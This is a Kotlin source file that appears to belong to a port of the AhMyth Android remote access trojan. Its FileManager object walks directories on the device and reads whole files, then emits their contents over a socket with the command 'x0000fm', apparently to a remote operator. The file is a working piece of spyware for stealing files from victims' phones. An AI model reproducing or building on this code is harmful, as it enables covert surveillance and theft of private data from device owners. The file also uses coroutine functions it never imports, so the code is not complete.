package ahmyth.mine.king.ahmyth

import android.util.Log
import org.json.JSONArray
import org.json.JSONObject
import java.io.BufferedInputStream
import java.io.File
import java.io.FileInputStream

object FileManager {

    private const val TAG = "FileManager"

    fun downloadFile(path: String) {
        if (path.isNullOrEmpty()) return

        CoroutineScope(Dispatchers.IO).launch {
            try {
                val file = File(path)
                if (!file.exists()) return@launch

                val size = file.length().toInt()
                val data = ByteArray(size)

                BufferedInputStream(FileInputStream(file)).use { buf ->
                    buf.read(data, 0, size)
                }

                val json = JSONObject()
                json.put("file", true)
                json.put("name", file.name)
                json.put("buffer", data)

                val socket = ConnectionManager.getSocket()
                socket?.emit("x0000fm", arrayOf(json))
            } catch (e: Exception) {
                Log.e(TAG, "Error downloading file", e)
            }
        }
    }

    fun walk(path: String): JSONArray {
        val values = JSONArray()

        try {
            val dir = File(path)
            if (!dir.canRead()) {
                Log.d(TAG, "Cannot read directory: $path")
                return values
            }

            val files = dir.listFiles()
            if (files == null) return values

            // Add parent directory entry
            val parentObj = JSONObject()
            parentObj.put("name", "../")
            parentObj.put("isDir", true)
            parentObj.put("path", dir.parent)
            values.put(parentObj)

            for (file in files) {
                if (file.name.startsWith(".")) continue

                val fileObj = JSONObject()
                fileObj.put("name", file.name)
                fileObj.put("isDir", file.isDirectory)
                fileObj.put("path", file.absolutePath)
                values.put(fileObj)
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error walking directory", e)
        }

        return values
    }
}